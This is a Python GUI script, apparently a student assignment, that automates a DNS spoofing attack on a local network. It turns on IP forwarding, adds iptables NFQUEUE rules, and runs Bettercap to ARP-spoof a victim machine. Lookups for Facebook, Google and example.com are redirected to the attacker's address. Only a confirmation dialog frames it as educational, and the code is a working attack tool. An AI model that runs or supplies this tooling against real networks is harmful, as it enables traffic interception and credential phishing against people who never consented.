# DNS Spoofing Practical Demo GUI - Full Working Version
# Assignment submission - Baibhav
# Victim: 192.168.1.73 | Kali: 192.168.1.67
# Run with: sudo python3 dns_spoof_gui.py

import tkinter as tk
from tkinter import ttk, messagebox, scrolledtext
import threading
import time
import subprocess

class DNSSpoofingGUI:
    def __init__(self, root):
        self.root = root
        self.root.title("DNS Spoofing Practical Demo")
        self.root.geometry("950x700")
        self.root.resizable(False, False)
        self.root.configure(bg="#1e1e2e")

        self.running = False
        self.thread = None

        self.create_widgets()

    def create_widgets(self):
        title = tk.Label(self.root, text="DNS Spoofing Practical Demo",
                         font=("Helvetica", 22, "bold"), fg="#cdd6f4", bg="#1e1e2e")
        title.pack(pady=20)

        main_frame = tk.Frame(self.root, bg="#1e1e2e")
        main_frame.pack(pady=10, padx=30, fill="both", expand=True)

        left_frame = tk.LabelFrame(main_frame, text=" Controls ", bg="#302d41", fg="#fab387",
                                   font=("Helvetica", 13, "bold"), padx=15, pady=15)
        left_frame.pack(side="left", fill="y", padx=10)

        tk.Label(left_frame, text="Network Interface:", bg="#302d41", fg="white").pack(anchor="w", pady=8)
        self.iface_var = tk.StringVar(value="wlan0")
        ttk.Entry(left_frame, textvariable=self.iface_var, width=18).pack(anchor="w")

        tk.Label(left_frame, text="Victim IP (2nd laptop):", bg="#302d41", fg="white").pack(anchor="w", pady=8)
        self.victim_ip_var = tk.StringVar(value="192.168.1.73")
        ttk.Entry(left_frame, textvariable=self.victim_ip_var, width=18).pack(anchor="w")

        tk.Label(left_frame, text="Your IP (Kali):", bg="#302d41", fg="white").pack(anchor="w", pady=8)
        self.my_ip_var = tk.StringVar(value="192.168.1.67")
        ttk.Entry(left_frame, textvariable=self.my_ip_var, width=18).pack(anchor="w")

        tk.Label(left_frame, text="Domains to spoof (comma separated):", bg="#302d41", fg="white").pack(anchor="w", pady=8)
        self.domains_var = tk.StringVar(value="www.example.com,example.com,www.facebook.com,facebook.com,www.google.com,google.com")
        ttk.Entry(left_frame, textvariable=self.domains_var, width=35).pack(anchor="w")

        btn_frame = tk.Frame(left_frame, bg="#302d41")
        btn_frame.pack(pady=30)

        self.start_btn = tk.Button(btn_frame, text="START SPOOFING", command=self.start_spoof,
                                   bg="#a6e3a1", fg="black", font=("Helvetica", 12, "bold"), width=20)
        self.start_btn.pack(pady=8)

        self.stop_btn = tk.Button(btn_frame, text="STOP", command=self.stop_spoof,
                                  bg="#f38ba8", fg="white", font=("Helvetica", 12, "bold"), width=20, state="disabled")
        self.stop_btn.pack(pady=8)

        tk.Button(btn_frame, text="Clear Log", command=self.clear_log,
                  bg="#fab387", fg="black", font=("Helvetica", 11), width=20).pack(pady=8)

        log_frame = tk.LabelFrame(main_frame, text=" Log & Status ", bg="#302d41", fg="#fab387",
                                  font=("Helvetica", 13, "bold"), padx=15, pady=15)
        log_frame.pack(side="right", fill="both", expand=True, padx=10)

        self.log_text = scrolledtext.ScrolledText(log_frame, bg="#1e1e2e", fg="#cdd6f4",
                                                  font=("Consolas", 11), height=30, width=85)
        self.log_text.pack(fill="both", expand=True)

        self.status_label = tk.Label(self.root, text="Status: Idle", fg="#f38ba8", bg="#1e1e2e",
                                     font=("Helvetica", 12, "bold"))
        self.status_label.pack(pady=15)

    def log(self, msg, color="white"):
        ts = time.strftime("%H:%M:%S")
        self.log_text.insert(tk.END, f"[{ts}] {msg}\n", f"c_{color}")
        self.log_text.tag_config("c_green", foreground="#a6e3a1")
        self.log_text.tag_config("c_red",   foreground="#f38ba8")
        self.log_text.tag_config("c_yellow",foreground="#fab387")
        self.log_text.tag_config("c_blue",  foreground="#89b4fa")
        self.log_text.see(tk.END)

    def clear_log(self):
        self.log_text.delete(1.0, tk.END)

    def start_spoof(self):
        self.log("START button pressed", "red")

        if self.running:
            self.log("Already running", "yellow")
            return

        if not messagebox.askyesno("Warning", "Educational use only!\nOnly on your own devices/network.\nProceed?"):
            self.log("Cancelled", "yellow")
            return

        iface   = self.iface_var.get().strip()
        victim  = self.victim_ip_var.get().strip()
        my_ip   = self.my_ip_var.get().strip()
        domains = [d.strip() for d in self.domains_var.get().split(",") if d.strip()]

        if not all([iface, victim, my_ip, domains]):
            messagebox.showerror("Error", "Fill all fields!")
            self.log("Missing input", "red")
            return

        self.running = True
        self.start_btn.config(state="disabled")
        self.stop_btn.config(state="normal")
        self.status_label.config(text="Status: Spoofing...", fg="#a6e3a1")

        self.log(f"Starting → Victim: {victim} | Kali: {my_ip} | Domains: {', '.join(domains)}", "green")

        self.thread = threading.Thread(target=self._run_spoof, args=(iface, victim, my_ip, domains))
        self.thread.daemon = True
        self.thread.start()

    def _run_spoof(self, iface, victim, my_ip, domains):
        try:
            self.log("Enabling IP forwarding...", "yellow")
            subprocess.run("echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward", shell=True, check=True)

            self.log("Adding DNS interception rules (NFQUEUE)...", "yellow")
            subprocess.run("sudo iptables -F FORWARD", shell=True, check=False)
            subprocess.run("sudo iptables -I FORWARD -p udp --dport 53 -j NFQUEUE --queue-num 0", shell=True, check=False)
            subprocess.run("sudo iptables -I FORWARD -p tcp --dport 53 -j NFQUEUE --queue-num 0", shell=True, check=False)

            self.log("Launching Bettercap...", "yellow")
            cmd = (
                f"sudo bettercap -iface {iface} -no-colors "
                f"-eval \"set arp.spoof.targets {victim}; arp.spoof on; "
                f"set dns.spoof.domains {','.join(domains)}; "
                f"set dns.spoof.address {my_ip}; dns.spoof on; "
                f"net.probe on\""
            )

            self.log(f"Command: {cmd}", "yellow")
            self.bettercap_proc = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)

            self.log("Bettercap running - watching output...", "green")

            while self.running:
                line = self.bettercap_proc.stdout.readline()
                if line:
                    self.log(line.strip())
                err = self.bettercap_proc.stderr.readline()
                if err:
                    self.log(err.strip(), "red")
                time.sleep(0.2)

        except Exception as e:
            self.log(f"Error: {str(e)}", "red")
        finally:
            self.running = False
            self.root.after(0, self._reset_ui)

    def _reset_ui(self):
        self.start_btn.config(state="normal")
        self.stop_btn.config(state="disabled")
        self.status_label.config(text="Status: Idle", fg="#f38ba8")
        self.log("GUI reset to idle", "yellow")

    def stop_spoof(self):
        if self.running:
            self.running = False
            self.log("STOP pressed - cleaning up", "yellow")
            subprocess.run("sudo pkill -f bettercap", shell=True)
            self.log("Bettercap stopped", "green")
            subprocess.run("sudo iptables -F", shell=True, check=False)
            subprocess.run("sudo iptables -t nat -F", shell=True, check=False)
            self.log("iptables cleared", "green")
            self.status_label.config(text="Status: Stopping...", fg="#fab387")

if __name__ == "__main__":
    root = tk.Tk()
    app = DNSSpoofingGUI(root)
    root.mainloop()
